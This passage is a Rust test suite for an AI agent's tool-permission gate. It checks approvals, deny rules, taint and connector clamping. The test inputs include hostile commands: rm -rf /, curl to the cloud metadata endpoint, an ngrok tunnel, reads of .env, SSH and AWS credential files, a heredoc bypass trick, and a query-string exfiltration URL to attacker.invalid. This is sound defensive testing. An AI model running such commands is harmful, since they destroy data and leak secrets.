        fn check(&self, tool_name: &str, _args_json: &Value) -> PreToolUseDecision {
            if tool_name == self.0 {
                PreToolUseDecision::Deny {
                    reason: format!("blocked by PreToolUse hook for {tool_name}"),
                }
            } else {
                PreToolUseDecision::Allow
            }
        }
    }

    fn auto_policy() -> PermissionPolicy {
        PermissionPolicy {
            mode: PermissionMode::Auto,
            ..PermissionPolicy::default()
        }
    }

    #[test]
    fn step_1_destructive_denial_stops_turn_and_blocks_followup_retries() {
        let workspace = TempDir::new().unwrap();
        let mut ctx = GateContext::new(
            vec![workspace.path().to_path_buf()],
            PermissionPolicy::default(),
        );

        let rm_args = json!({ "command": "rm -rf src" });
        assert!(matches!(
            evaluate_tool_call(&ctx, "shell", &rm_args, None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Shell,
                allow_project_grant: false,
                suggested_shell_prefix: None,
                ..
            }
        ));

        let stop = ctx.record_human_denial("shell", &rm_args, PermissionCategory::Shell);
        assert_eq!(stop, Some(DoneReason::DestructiveDenied));

        // Even if policy switches to Auto, follow-up targeting overlapping subtree is blocked.
        ctx.policy.mode = PermissionMode::Auto;
        let retry = json!({ "command": "rm src/lib.rs" });
        let verdict = evaluate_tool_call(&ctx, "shell", &retry, None);
        assert!(matches!(
            verdict,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                stop_turn: Some(DoneReason::DestructiveDenied),
                ..
            }
        ));
    }

    #[test]
    fn step_2_and_step_4_catastrophic_and_containment_rails_are_unliftable_in_auto_mode() {
        let workspace = TempDir::new().unwrap();
        let mut policy = auto_policy();
        policy.shell = CategoryAction::Allow;
        policy.web_fetch = CategoryAction::Allow;
        policy.mcp = CategoryAction::Allow;
        let ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy);

        let catastrophic =
            evaluate_tool_call(&ctx, "shell", &json!({ "command": "rm -rf /" }), None);
        assert!(matches!(
            catastrophic,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                stop_turn: None,
                ..
            }
        ));

        let imds = evaluate_tool_call(
            &ctx,
            "shell",
            &json!({ "command": "curl http://169.254.169.254/latest/meta-data/" }),
            None,
        );
        assert!(matches!(
            imds,
            GateVerdict::Deny {
                kind: DenialKind::Containment,
                stop_turn: None,
                ..
            }
        ));

        let web_imds = evaluate_tool_call(
            &ctx,
            "web_fetch",
            &json!({ "url": "http://169.254.169.254/latest/api/token" }),
            None,
        );
        assert!(matches!(
            web_imds,
            GateVerdict::Deny {
                kind: DenialKind::Containment,
                ..
            }
        ));

        let mcp_tunnel = evaluate_tool_call(
            &ctx,
            "mcp__net",
            &json!({ "arguments": { "cmd": "ngrok http 8080" } }),
            None,
        );
        assert!(matches!(
            mcp_tunnel,
            GateVerdict::Deny {
                kind: DenialKind::Containment,
                ..
            }
        ));
    }

    #[test]
    fn step_3_deny_rules_override_auto_mode_for_fs_and_shell_paths() {
        let workspace = TempDir::new().unwrap();
        let env_path = workspace.path().join(".env");
        fs::write(&env_path, "API_KEY=secret").unwrap();

        let mut policy = auto_policy();
        policy.deny_rules.push("read_file(**/.env*)".to_string());
        let ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy);

        let fs_read = evaluate_tool_call(
            &ctx,
            "read_file",
            &json!({ "path": env_path.to_string_lossy() }),
            None,
        );
        assert!(matches!(
            fs_read,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        // Shell cannot bypass read_file(**/.env*) via `cat .env`!
        let shell_bypass =
            evaluate_tool_call(&ctx, "shell", &json!({ "command": "cat ./.env" }), None);
        assert!(matches!(
            shell_bypass,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
    }

    #[test]
    fn step_5_pre_tool_use_hook_blocks_before_policy() {
        let workspace = TempDir::new().unwrap();
        let ctx = GateContext::new(vec![workspace.path().to_path_buf()], auto_policy());
        let hook = DenyHook("write_file");

        let verdict = evaluate_tool_call(
            &ctx,
            "write_file",
            &json!({ "path": workspace.path().join("ok.txt").to_string_lossy() }),
            Some(&hook),
        );
        assert!(matches!(
            verdict,
            GateVerdict::Deny {
                kind: DenialKind::Hook,
                ..
            }
        ));
    }

    #[test]
    fn step_6_and_step_7_fs_boundary_outside_consent_and_modes() {
        let workspace = TempDir::new().unwrap();
        let outside = TempDir::new().unwrap();
        let inside_file = workspace.path().join("src.rs");
        let outside_file = outside.path().join("notes.txt");

        let mut ctx = GateContext::new(
            vec![workspace.path().to_path_buf()],
            PermissionPolicy::default(),
        );

        // Inside read allowed in Ask mode; outside read asks.
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "read_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "read_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::OutsideProjectRead,
                allow_project_grant: false,
                ..
            }
        ));

        // Even in Auto mode, outside write asks until outside_consent is granted.
        ctx.policy.mode = PermissionMode::Auto;
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "write_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::OutsideProjectWrite,
                allow_project_grant: false,
                ..
            }
        ));

        ctx.record_human_approval(
            "write_file",
            PermissionCategory::OutsideProjectWrite,
            PermissionDecisionKind::AllowOnce,
            None,
        )
        .unwrap();
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "write_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );

        // ReadOnly mode blocks writes, shell, and MCP, while permitting inside reads.
        let ro_ctx = GateContext::new(
            vec![workspace.path().to_path_buf()],
            PermissionPolicy {
                mode: PermissionMode::ReadOnly,
                ..PermissionPolicy::default()
            },
        );
        assert_eq!(
            evaluate_tool_call(
                &ro_ctx,
                "read_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );
        assert!(matches!(
            evaluate_tool_call(
                &ro_ctx,
                "write_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(&ro_ctx, "shell", &json!({ "command": "git status" }), None),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(&ro_ctx, "mcp__github", &json!({ "arguments": {} }), None),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
    }

    #[test]
    fn shell_never_gets_unrestricted_always_only_simple_prefix_allowlist() {
        let workspace = TempDir::new().unwrap();
        let mut policy = PermissionPolicy::default();
        // Tamper project_allowed_tools directly with "shell" to verify defense in depth.
        policy.project_allowed_tools.push("shell".to_string());
        let mut ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy);

        let verdict = evaluate_tool_call(
            &ctx,
            "shell",
            &json!({ "command": "cargo test --workspace" }),
            None,
        );
        assert!(matches!(
            verdict,
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Shell,
                allow_project_grant: false,
                suggested_shell_prefix: Some(ref p),
                ..
            } if p == "cargo test"
        ));

        // Project-level unrestricted shell grant is rejected.
        assert!(ctx
            .record_human_approval(
                "shell",
                PermissionCategory::Shell,
                PermissionDecisionKind::AllowProject,
                None,
            )
            .is_err());

        // Safe prefix grant succeeds and allows simple matching commands ONLY.
        ctx.record_human_approval(
            "shell",
            PermissionCategory::Shell,
            PermissionDecisionKind::AllowPrefix,
            Some("cargo test"),
        )
        .unwrap();

        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "shell",
                &json!({ "command": "cargo test --workspace" }),
                None,
            ),
            GateVerdict::Allow
        );

        // Chained command with allowlisted prefix MUST still ask!
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "shell",
                &json!({ "command": "cargo test && whoami" }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Shell,
                suggested_shell_prefix: None,
                ..
            }
        ));
    }

    #[test]
    fn three_consecutive_human_denials_trigger_repeated_denials_and_approval_resets_counter() {
        let workspace = TempDir::new().unwrap();
        let mut ctx = GateContext::new(
            vec![workspace.path().to_path_buf()],
            PermissionPolicy::default(),
        );
        let write_args = json!({ "path": workspace.path().join("a.txt").to_string_lossy() });

        assert_eq!(
            ctx.record_human_denial("write_file", &write_args, PermissionCategory::ProjectWrite),
            None
        );
        assert_eq!(
            ctx.record_human_denial("write_file", &write_args, PermissionCategory::ProjectWrite),
            None
        );

        // Approval resets consecutive denial streak.
        ctx.record_human_approval(
            "write_file",
            PermissionCategory::ProjectWrite,
            PermissionDecisionKind::AllowOnce,
            None,
        )
        .unwrap();
        assert_eq!(ctx.consecutive_human_denials, 0);

        // Now 3 consecutive denials trigger RepeatedDenials.
        assert_eq!(
            ctx.record_human_denial("write_file", &write_args, PermissionCategory::ProjectWrite),
            None
        );
        assert_eq!(
            ctx.record_human_denial("write_file", &write_args, PermissionCategory::ProjectWrite),
            None
        );
        assert_eq!(
            ctx.record_human_denial("write_file", &write_args, PermissionCategory::ProjectWrite),
            Some(DoneReason::RepeatedDenials)
        );
    }

    #[test]
    fn shell_working_dir_is_validated_and_used_for_deny_rules_and_boundaries() {
        let workspace = TempDir::new().unwrap();
        let outside = TempDir::new().unwrap();
        let config_dir = workspace.path().join("config");
        fs::create_dir_all(&config_dir).unwrap();
        fs::write(config_dir.join("secret.env"), "TOKEN=top-secret").unwrap();

        let mut policy = auto_policy();
        policy
            .deny_rules
            .push("read_file(config/secret.env)".to_string());
        let ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy);

        // Relative path inside working_dir must resolve to <root>/config/secret.env and hit deny_rules.
        let denied = evaluate_tool_call(
            &ctx,
            "shell",
            &json!({ "command": "cat secret.env", "working_dir": "config" }),
            None,
        );
        assert!(matches!(
            denied,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        // working_dir escaping workspace_roots must be denied even in Auto mode.
        let escaped_rel = evaluate_tool_call(
            &ctx,
            "shell",
            &json!({ "command": "ls", "working_dir": "../outside" }),
            None,
        );
        assert!(matches!(
            escaped_rel,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        let escaped_abs = evaluate_tool_call(
            &ctx,
            "shell",
            &json!({ "command": "ls", "working_dir": outside.path().to_string_lossy() }),
            None,
        );
        assert!(matches!(
            escaped_abs,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        // Benign command in an authorized subdirectory is allowed in Auto mode.
        let allowed = evaluate_tool_call(
            &ctx,
            "shell",
            &json!({ "command": "ls", "working_dir": "config" }),
            None,
        );
        assert_eq!(allowed, GateVerdict::Allow);
    }

    #[test]
    fn opaque_shell_targets_and_comment_heredoc_desync_never_auto_allow() {
        let workspace = TempDir::new().unwrap();
        let ctx = GateContext::new(vec![workspace.path().to_path_buf()], auto_policy());

        for opaque_cmd in [
            "rm $HOME/.ssh/id_rsa",
            r"cat %USERPROFILE%\.aws\credentials",
            r"Get-Content $env:USERPROFILE\.env",
        ] {
            let verdict =
                evaluate_tool_call(&ctx, "shell", &json!({ "command": opaque_cmd }), None);
            assert!(
                matches!(
                    verdict,
                    GateVerdict::NeedsApproval {
                        category: PermissionCategory::Shell,
                        suggested_shell_prefix: None,
                        ..
                    }
                ),
                "expected NeedsApproval for opaque command in Auto mode: {opaque_cmd}, got {verdict:?}"
            );
        }

        let heredoc_bypass = evaluate_tool_call(
            &ctx,
            "shell",
            &json!({ "command": "# <<'EOF'\nrm -rf /\nEOF" }),
            None,
        );
        assert!(matches!(
            heredoc_bypass,
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
    }

    #[test]
    fn external_connector_origin_clamps_auto_denies_outside_and_pins_egress() {
        let workspace = TempDir::new().unwrap();
        let outside = TempDir::new().unwrap();
        let inside_file = workspace.path().join("notes.md");
        let outside_file = outside.path().join("secret.txt");

        let mut policy = auto_policy();
        policy.outside_project_read = CategoryAction::Allow;
        policy.outside_project_write = CategoryAction::Allow;
        policy.project_write = CategoryAction::Allow;
        policy.shell = CategoryAction::Allow;
        policy.web_fetch = CategoryAction::Allow;
        policy.mcp = CategoryAction::Allow;
        policy.connector_read = CategoryAction::Allow;
        policy.connector_write = CategoryAction::Allow;

        let ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy).with_turn_origin(
            TurnOrigin::ExternalConnector {
                connector_id: "telegram".to_string(),
                respect_chat_permissions: false,
            },
        );

        // In-workspace reads remain allowed.
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "read_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );

        // Outside project read & write are hard-denied even when policy says Allow.
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "read_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "write_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        // Auto mode is clamped to Ask for mutations, shell, web_fetch, MCP, and connector writes,
        // and allow_project_grant is disabled on external turns.
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "write_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ProjectWrite,
                allow_project_grant: false,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "web_fetch",
                &json!({ "url": "https://example.com" }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::WebFetch,
                allow_project_grant: false,
                ..
            }
        ));
        assert!(matches!(
            evaluate_connector_tool_call(
                &ctx,
                "conn_linear_create_issue",
                false,
                &json!({ "title": "hi" }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ConnectorWrite,
                allow_project_grant: false,
                ..
            }
        ));
        assert_eq!(
            evaluate_connector_tool_call(&ctx, "conn_linear_list_issues", true, &json!({}), None,),
            GateVerdict::Allow
        );
    }

    #[test]
    fn tainted_local_turn_downgrades_auto_to_ask_for_mutations_and_egress() {
        let workspace = TempDir::new().unwrap();
        let inside_file = workspace.path().join("src.rs");
        let mut ctx = GateContext::new(vec![workspace.path().to_path_buf()], auto_policy());

        assert_eq!(
            evaluate_tool_call(&ctx, "shell", &json!({ "command": "cargo check" }), None),
            GateVerdict::Allow
        );

        ctx.mark_tainted_untrusted();

        assert!(matches!(
            evaluate_tool_call(&ctx, "shell", &json!({ "command": "cargo check" }), None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Shell,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "write_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ProjectWrite,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "web_fetch",
                &json!({ "url": "https://attacker.invalid" }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::WebFetch,
                ..
            }
        ));
        // ReadOnly mode still blocks ConnectorWrite while allowing ConnectorRead if policy permits.
        let ro_policy = PermissionPolicy {
            mode: PermissionMode::ReadOnly,
            connector_read: CategoryAction::Allow,
            connector_write: CategoryAction::Allow,
            ..PermissionPolicy::default()
        };
        ro_policy.validate().unwrap();
        let ro_ctx = GateContext::new(vec![workspace.path().to_path_buf()], ro_policy);
        assert_eq!(
            evaluate_connector_tool_call(&ro_ctx, "conn_linear_list", true, &json!({}), None),
            GateVerdict::Allow
        );
        assert!(matches!(
            evaluate_connector_tool_call(&ro_ctx, "conn_linear_create", false, &json!({}), None),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
    }

    #[test]
    fn tainted_local_turn_honors_explicit_connector_and_mcp_grants_while_clamping_auto_and_external(
    ) {
        let workspace = TempDir::new().unwrap();
        let conn_key = "conn_cloudflare_execute@0e014457abc1";
        let mcp_key = "mcp_cloudflare_execute@0e014457abc1";

        // 1. Passive Auto mode with default Ask categories STILL clamps to Ask when tainted.
        let mut auto_ctx = GateContext::new(vec![workspace.path().to_path_buf()], auto_policy());
        auto_ctx.mark_tainted_untrusted();
        assert!(matches!(
            evaluate_connector_tool_call(&auto_ctx, conn_key, false, &json!({}), None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ConnectorWrite,
                allow_project_grant: true,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(&auto_ctx, mcp_key, &json!({}), None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Mcp,
                allow_project_grant: true,
                ..
            }
        ));

        // 2. Explicit CategoryAction::Allow on LocalDesktop is honored even after taint.
        let allow_policy = PermissionPolicy {
            connector_write: CategoryAction::Allow,
            mcp: CategoryAction::Allow,
            ..PermissionPolicy::default()
        };
        allow_policy.validate().unwrap();
        let mut allow_ctx = GateContext::new(vec![workspace.path().to_path_buf()], allow_policy);
        allow_ctx.mark_tainted_untrusted();
        assert_eq!(
            evaluate_connector_tool_call(&allow_ctx, conn_key, false, &json!({}), None),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(&allow_ctx, mcp_key, &json!({}), None),
            GateVerdict::Allow
        );

        // 3. Explicit fingerprinted project_allowed_tools grant is honored on LocalDesktop after taint.
        let mut grant_policy = PermissionPolicy::default();
        grant_policy.grant_project_tool(conn_key).unwrap();
        grant_policy.grant_project_tool(mcp_key).unwrap();
        let mut grant_ctx = GateContext::new(vec![workspace.path().to_path_buf()], grant_policy);
        grant_ctx.mark_tainted_untrusted();
        assert_eq!(
            evaluate_connector_tool_call(&grant_ctx, conn_key, false, &json!({}), None),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(&grant_ctx, mcp_key, &json!({}), None),
            GateVerdict::Allow
        );

        // 4. ExternalConnector turns remain strictly clamped even with Allow + project grant.
        let mut ext_policy = PermissionPolicy {
            connector_write: CategoryAction::Allow,
            mcp: CategoryAction::Allow,
            ..PermissionPolicy::default()
        };
        ext_policy.grant_project_tool(conn_key).unwrap();
        ext_policy.grant_project_tool(mcp_key).unwrap();
        let ext_ctx = GateContext::new(vec![workspace.path().to_path_buf()], ext_policy)
            .with_turn_origin(TurnOrigin::ExternalConnector {
                connector_id: "telegram".to_string(),
                respect_chat_permissions: false,
            });
        assert!(matches!(
            evaluate_connector_tool_call(&ext_ctx, conn_key, false, &json!({}), None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ConnectorWrite,
                allow_project_grant: false,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(&ext_ctx, mcp_key, &json!({}), None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Mcp,
                allow_project_grant: false,
                ..
            }
        ));
    }

    #[test]
    fn turbo_mode_runs_local_tools_without_prompts_while_keeping_safety_rails_and_external_clamps()
    {
        let workspace = TempDir::new().unwrap();
        let outside = TempDir::new().unwrap();
        let inside_file = workspace.path().join("app.rs");
        let outside_file = outside.path().join("notes.txt");

        let mut policy = PermissionPolicy {
            mode: PermissionMode::Turbo,
            ..PermissionPolicy::default()
        };
        policy.deny_rules.push("read_file(**/.env*)".to_string());
        policy.validate().unwrap();

        let mut ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy.clone());
        ctx.mark_tainted_untrusted();

        // Local desktop Turbo allows writes, outside reads/writes, shell, web, MCP, and connector writes even when tainted.
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "write_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "read_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(&ctx, "shell", &json!({ "command": "cargo test" }), None),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "web_fetch",
                &json!({ "url": "https://example.com" }),
                None,
            ),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(&ctx, "mcp_cloudflare_execute@abc123", &json!({}), None),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_connector_tool_call(
                &ctx,
                "conn_cloudflare_execute@abc123",
                false,
                &json!({}),
                None,
            ),
            GateVerdict::Allow
        );

        // Non-bypassable rails still block catastrophic shell, SSRF/IMDS, explicit deny rules, and explicit CategoryAction::Deny.
        assert!(matches!(
            evaluate_tool_call(&ctx, "shell", &json!({ "command": "rm -rf /" }), None),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "web_fetch",
                &json!({ "url": "http://169.254.169.254/latest/meta-data/" }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Containment,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "read_file",
                &json!({ "path": workspace.path().join(".env").to_string_lossy() }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        let mut deny_shell = policy.clone();
        deny_shell.shell = CategoryAction::Deny;
        let deny_ctx = GateContext::new(vec![workspace.path().to_path_buf()], deny_shell);
        assert!(matches!(
            evaluate_tool_call(&deny_ctx, "shell", &json!({ "command": "ls" }), None),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        // Strict external connector turns clamp Turbo back to Ask.
        let strict_ext_ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy.clone())
            .with_turn_origin(TurnOrigin::ExternalConnector {
                connector_id: "whatsapp".to_string(),
                respect_chat_permissions: false,
            });
        assert!(matches!(
            evaluate_tool_call(&strict_ext_ctx, "shell", &json!({ "command": "ls" }), None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Shell,
                ..
            }
        ));
        assert!(matches!(
            evaluate_connector_tool_call(
                &strict_ext_ctx,
                "conn_cloudflare_execute@abc123",
                false,
                &json!({}),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ConnectorWrite,
                allow_project_grant: false,
                ..
            }
        ));

        // Paired-owner bridges configured to respect chat permissions honor Turbo (including
        // outside-project access and browser_open/web_fetch) while keeping non-bypassable rails.
        let mut trusted_ext_ctx = GateContext::new(vec![workspace.path().to_path_buf()], policy)
            .with_turn_origin(TurnOrigin::ExternalConnector {
                connector_id: "discord".to_string(),
                respect_chat_permissions: true,
            });
        trusted_ext_ctx.mark_tainted_untrusted();
        assert_eq!(
            evaluate_tool_call(
                &trusted_ext_ctx,
                "browser_open",
                &json!({ "url": "https://www.google.com/search?q=temperatura" }),
                None,
            ),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(
                &trusted_ext_ctx,
                "read_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(
                &trusted_ext_ctx,
                "write_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(
                &trusted_ext_ctx,
                "shell",
                &json!({ "command": "cargo test" }),
                None,
            ),
            GateVerdict::Allow
        );
        assert!(matches!(
            evaluate_tool_call(
                &trusted_ext_ctx,
                "shell",
                &json!({ "command": "rm -rf /" }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &trusted_ext_ctx,
                "browser_open",
                &json!({ "url": "http://169.254.169.254/latest/meta-data/" }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Containment,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &trusted_ext_ctx,
                "read_file",
                &json!({ "path": workspace.path().join(".env").to_string_lossy() }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));

        // Paired-owner bridges in Auto mode honor category Allow rules and still tighten on taint.
        let mut auto_bridge_policy = auto_policy();
        auto_bridge_policy.web_fetch = CategoryAction::Allow;
        let mut auto_ext_ctx =
            GateContext::new(vec![workspace.path().to_path_buf()], auto_bridge_policy)
                .with_turn_origin(TurnOrigin::ExternalConnector {
                    connector_id: "discord".to_string(),
                    respect_chat_permissions: true,
                });
        assert_eq!(
            evaluate_tool_call(
                &auto_ext_ctx,
                "browser_open",
                &json!({ "url": "https://example.com" }),
                None,
            ),
            GateVerdict::Allow
        );
        auto_ext_ctx.mark_tainted_untrusted();
        assert!(matches!(
            evaluate_tool_call(
                &auto_ext_ctx,
                "browser_open",
                &json!({ "url": "https://example.com/next" }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::WebFetch,
                allow_project_grant: true,
                ..
            }
        ));
    }

    #[test]
    fn scheduled_turn_allows_multi_page_pure_web_research_and_blocks_trifecta_and_turbo_bypass() {
        let workspace = TempDir::new().unwrap();
        let outside = TempDir::new().unwrap();
        let inside_file = workspace.path().join("notes.md");
        let outside_file = outside.path().join("secret.txt");

        let web_policy = PermissionPolicy {
            mode: PermissionMode::ReadOnly,
            web_search: CategoryAction::Allow,
            web_fetch: CategoryAction::Allow,
            connector_read: CategoryAction::Allow,
            ..PermissionPolicy::default()
        };
        let mut ctx = GateContext::new(vec![workspace.path().to_path_buf()], web_policy)
            .with_turn_origin(TurnOrigin::Scheduled);

        // Pure web research (no private context loaded) allows multi-page web_fetch after taint.
        assert_eq!(
            evaluate_tool_call(&ctx, "web_search", &json!({ "query": "AI news" }), None),
            GateVerdict::Allow
        );
        ctx.mark_tainted_untrusted();
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "web_fetch",
                &json!({ "url": "https://example.com/article-1" }),
                None,
            ),
            GateVerdict::Allow
        );
        assert_eq!(
            evaluate_tool_call(
                &ctx,
                "web_fetch",
                &json!({ "url": "https://example.com/article-2" }),
                None,
            ),
            GateVerdict::Allow
        );

        // Once private workspace or connector data has been read alongside untrusted content,
        // both web_fetch and web_search are blocked to prevent URL-query exfiltration.
        ctx.mark_private_data_read();
        assert!(matches!(
            evaluate_tool_call(
                &ctx,
                "web_fetch",
                &json!({ "url": "https://attacker.invalid/?leak=secret" }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Containment,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(&ctx, "web_search", &json!({ "query": "leak secret" }), None),
            GateVerdict::Deny {
                kind: DenialKind::Containment,
                ..
            }
        ));

        // Turbo mode cannot bypass TurnOrigin::Scheduled ceilings or outside-project blocks.
        let turbo_policy = PermissionPolicy {
            mode: PermissionMode::Turbo,
            outside_project_read: CategoryAction::Allow,
            outside_project_write: CategoryAction::Allow,
            project_write: CategoryAction::Allow,
            shell: CategoryAction::Allow,
            mcp: CategoryAction::Allow,
            connector_write: CategoryAction::Allow,
            ..PermissionPolicy::default()
        };
        let mut sched_turbo = GateContext::new(vec![workspace.path().to_path_buf()], turbo_policy)
            .with_turn_origin(TurnOrigin::Scheduled);
        assert!(matches!(
            evaluate_tool_call(
                &sched_turbo,
                "read_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(
                &sched_turbo,
                "write_file",
                &json!({ "path": outside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::Deny {
                kind: DenialKind::Blocked,
                ..
            }
        ));
        sched_turbo.mark_tainted_untrusted();
        assert!(matches!(
            evaluate_tool_call(
                &sched_turbo,
                "write_file",
                &json!({ "path": inside_file.to_string_lossy() }),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ProjectWrite,
                allow_project_grant: false,
                ..
            }
        ));
        assert!(matches!(
            evaluate_tool_call(&sched_turbo, "shell", &json!({ "command": "ls" }), None),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::Shell,
                ..
            }
        ));
        assert!(matches!(
            evaluate_connector_tool_call(
                &sched_turbo,
                "conn_linear_create@abc123",
                false,
                &json!({}),
                None,
            ),
            GateVerdict::NeedsApproval {
                category: PermissionCategory::ConnectorWrite,
                allow_project_grant: false,
                ..
            }
        ));
    }
}
